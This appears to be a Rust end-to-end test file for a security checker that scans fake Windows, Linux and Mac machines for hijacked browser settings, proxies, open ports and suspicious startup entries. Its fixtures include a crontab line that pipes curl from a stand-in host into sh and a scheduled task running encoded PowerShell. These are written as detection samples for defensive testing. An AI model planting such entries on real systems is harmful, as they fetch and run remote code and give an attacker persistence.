//! End-to-end collection against fake machines. 2026-12-31 (Claude).
mod common;
use common::{Fake, scratch};
use glorfindel_checks::collect::{self, Os, Roots};
use glorfindel_checks::report::{Report, Severity};
use std::path::Path;

fn write(root: &Path, relative: &str, content: &str) {
    let path = root.join(relative);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, content).unwrap();
}

fn roots(os: Os, name: &str) -> Roots {
    let base = scratch(name);
    Roots {
        os,
        home: base.join("home"),
        system: base.join("sys"),
    }
}

fn has(report: &Report, severity: Severity, needle: &str) -> bool {
    report
        .findings
        .iter()
        .any(|f| f.severity == severity && format!("{} {}", f.subject, f.detail).contains(needle))
}

fn skipped(report: &Report, needle: &str) -> bool {
    report.not_checked.iter().any(|s| s.contains(needle))
}

const HIJACK: &str = r#"{"homepage":"http://evil.test/"}"#;
const EXTENSIONS: &str =
    r#"{"extensions":{"settings":{"abc":{"location":4,"manifest":{"name":"Dev"}}}}}"#;

#[test]
fn a_windows_machine_is_checked_end_to_end() {
    let r = roots(Os::Windows, "win");
    let chrome = "AppData/Local/Google/Chrome/User Data";
    write(&r.home, &format!("{chrome}/Default/Preferences"), HIJACK);
    write(
        &r.home,
        &format!("{chrome}/Profile 1/Secure Preferences"),
        EXTENSIONS,
    );
    write(
        &r.home,
        "AppData/Roaming/Opera Software/Opera Stable/Preferences",
        HIJACK,
    );
    write(
        &r.system,
        "Windows/System32/drivers/etc/hosts",
        "10.0.0.1 google.com\n",
    );
    write(
        &r.system,
        "Windows/System32/LogFiles/Firewall/pfirewall.log",
        "#Fields: action protocol dst-port path\nDROP TCP 3389 RECEIVE\n",
    );
    let fake = Fake::new(&[
        (
            "Get-ScheduledTask",
            Ok(r#"[{"source":"scheduled task","name":"\\Up","command":"powershell -enc AAA"}]"#),
        ),
        (
            "Get-NetFirewallProfile",
            Ok(r#"{"name":"Public","enabled":"False"}"#),
        ),
        (
            "Get-NetTCPConnection",
            Ok(r#"{"state":"Listen","local":"0.0.0.0:3389","process":"svchost"}"#),
        ),
        (
            "ProxyEnable",
            Ok(r#"{"source":"Windows proxy","name":"AutoConfigURL","value":"http://p.test"}"#),
        ),
        ("powercfg", Ok("381b4222-f694-41f0-9685-ff5bb260df2e")),
    ]);
    let report = collect::all(&r, &fake, &[]);
    for (severity, needle) in [
        (Severity::Warn, "Chrome/Default home page"),
        (Severity::Warn, "Chrome/Profile 1: Dev"),
        (Severity::Warn, "Opera/Opera Stable"),
        (Severity::Warn, "google.com"),
        (Severity::Warn, "encoded PowerShell"),
        (Severity::Warn, "Public"),
        (Severity::Warn, "AutoConfigURL"),
        (Severity::Review, "svchost"),
        (Severity::Review, "power plan"),
        (Severity::Info, "RECEIVE DROP TCP 3389"),
    ] {
        assert!(has(&report, severity, needle), "{needle}: {report:#?}");
    }
    assert!(skipped(&report, "administrator-only"));
}

#[test]
fn windows_command_failures_are_listed_not_hidden() {
    let r = roots(Os::Windows, "winfail");
    let report = collect::all(&r, &Fake::default(), &[]);
    for needle in [
        "startup items",
        "firewall profiles",
        "firewall log",
        "connections",
        "power plan",
        "system proxy",
        "hosts file",
        "no browser profile",
    ] {
        assert!(
            skipped(&report, needle),
            "{needle}: {:?}",
            report.not_checked
        );
    }
    assert!(report.findings.is_empty());
}

#[test]
fn a_linux_machine_is_checked_end_to_end() {
    let r = roots(Os::Linux, "linux");
    write(&r.home, ".config/chromium/Default/Preferences", EXTENSIONS);
    write(
        &r.home,
        ".mozilla/firefox/p1/prefs.js",
        "user_pref(\"network.proxy.type\", 1);\n",
    );
    write(
        &r.home,
        ".mozilla/firefox/p1/extensions.json",
        r#"{"addons":[{"type":"extension","id":"bad@x","location":"app-profile"}]}"#,
    );
    write(&r.home, ".config/autostart/a.desktop", "Exec=/tmp/x\n");
    write(
        &r.home,
        ".config/systemd/user/u.service",
        "ExecStart=/usr/bin/ok\n",
    );
    write(
        &r.system,
        "etc/crontab",
        "* * * * * root curl http://x.test | sh\n",
    );
    write(&r.system, "etc/cron.d/job", "@daily root /usr/bin/job\n");
    write(&r.system, "etc/hosts", "127.0.0.1 localhost\n");
    let fake = Fake::new(&[
        ("ufw status", Ok("Status: inactive")),
        (
            "ss -tunapH",
            Ok("tcp LISTEN 0 1 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1,fd=3))"),
        ),
    ]);
    let report = collect::all(&r, &fake, &["bad@x".to_string()]);
    for (severity, needle) in [
        (Severity::Warn, "Chromium/Default: Dev"),
        (Severity::Warn, "known-bad"),
        (Severity::Warn, "proxy mode"),
        (Severity::Warn, "pipes into a shell"),
        (Severity::Warn, "not active"),
        (Severity::Review, "autostart: a.desktop"),
        (Severity::Review, "sshd"),
        (Severity::Info, "/usr/bin/ok"),
        (Severity::Info, "/usr/bin/job"),
    ] {
        assert!(has(&report, severity, needle), "{needle}: {report:#?}");
    }
    assert!(skipped(&report, "power plan"));
    assert!(
        !fake
            .calls
            .borrow()
            .iter()
            .any(|c| c.starts_with("powershell"))
    );
}

#[test]
fn a_mac_is_checked_end_to_end() {
    let r = roots(Os::Mac, "mac");
    let plist =
        "<plist version=\"1.0\"><dict><key>Program</key><string>/tmp/x</string></dict></plist>";
    write(&r.home, "Library/LaunchAgents/a.plist", plist);
    write(&r.system, "Library/LaunchAgents/b.plist", plist);
    write(&r.system, "Library/LaunchDaemons/c.plist", "garbage");
    write(&r.system, "Library/LaunchDaemons/readme.txt", "ignored");
    write(
        &r.home,
        "Library/Application Support/Google/Chrome/Default/Preferences",
        HIJACK,
    );
    let fake = Fake::new(&[("getglobalstate", Ok("Firewall is disabled. (State = 0)"))]);
    let report = collect::all(&r, &fake, &[]);
    assert!(has(&report, Severity::Review, "LaunchAgent (user)"));
    assert!(has(&report, Severity::Review, "LaunchAgent: b.plist"));
    assert!(has(&report, Severity::Warn, "application firewall"));
    assert!(has(&report, Severity::Warn, "Chrome/Default"));
    for needle in ["c.plist", "Safari", "not implemented on macOS"] {
        assert!(
            skipped(&report, needle),
            "{needle}: {:?}",
            report.not_checked
        );
    }
}

#[test]
fn corrupt_settings_are_reported_as_unchecked() {
    let r = roots(Os::Linux, "corrupt");
    write(&r.home, ".config/google-chrome/Default/Preferences", "{");
    write(&r.home, ".mozilla/firefox/p/extensions.json", "{");
    let mut report = Report::default();
    collect::browsers(&r, &[], &mut report);
    assert!(skipped(&report, "Chrome/Default"));
    assert!(skipped(&report, "Firefox/p"));
}

#[test]
fn a_directory_where_a_file_belongs_is_not_read() {
    let r = roots(Os::Linux, "isdir");
    std::fs::create_dir_all(r.system.join("etc/crontab")).unwrap();
    let mut report = Report::default();
    collect::startup(&r, &Fake::default(), &mut report);
    assert!(skipped(&report, "not a regular file"));
}

#[test]
fn every_platform_lists_its_browser_folders() {
    for (os, count) in [(Os::Windows, 5), (Os::Linux, 5), (Os::Mac, 4)] {
        let r = roots(os, "paths");
        let list = collect::chromium_roots(&r);
        assert_eq!(list.len(), count);
        assert!(list.iter().all(|(_, p)| p.starts_with(&r.home)));
    }
}

#[test]
fn a_failed_startup_section_is_unchecked_while_the_rest_is_graded() {
    let r = roots(Os::Windows, "partial");
    let fake = Fake::new(&[(
        "Get-ScheduledTask",
        Ok(
            r#"[{"source":"error","name":"scheduled tasks","command":"access denied"},
               {"source":"Run key","name":"a","command":"a.exe"}]"#,
        ),
    )]);
    let mut report = Report::default();
    collect::startup(&r, &fake, &mut report);
    assert!(skipped(&report, "scheduled tasks: access denied"));
    assert!(skipped(&report, "COM-handler"));
    assert_eq!(report.findings.len(), 1);
}

#[test]
fn opera_gx_and_its_side_profiles_are_scanned() {
    let r = roots(Os::Windows, "gx");
    let base = "AppData/Roaming/Opera Software/Opera GX Stable";
    write(
        &r.home,
        &format!("{base}/_side_profiles/one/Preferences"),
        HIJACK,
    );
    let mut report = Report::default();
    collect::browsers(&r, &[], &mut report);
    assert!(has(&report, Severity::Warn, "Opera GX/one"));
}

#[test]
fn an_oversized_settings_file_is_skipped_and_said_so() {
    let r = roots(Os::Linux, "huge");
    let path = r.home.join(".config/chromium/Default/Preferences");
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    // A sparse file: the length is over the limit but nothing is written.
    std::fs::File::create(&path)
        .unwrap()
        .set_len(65 * 1024 * 1024)
        .unwrap();
    let mut report = Report::default();
    collect::browsers(&r, &[], &mut report);
    assert!(skipped(&report, "not a regular file of a reasonable size"));
}

#[test]
fn a_file_where_a_folder_belongs_is_reported() {
    let r = roots(Os::Mac, "notdir");
    write(&r.home, "Library/LaunchAgents", "not a folder");
    let mut report = Report::default();
    collect::startup(&r, &Fake::default(), &mut report);
    assert!(skipped(&report, "LaunchAgents"), "{:?}", report.not_checked);
}
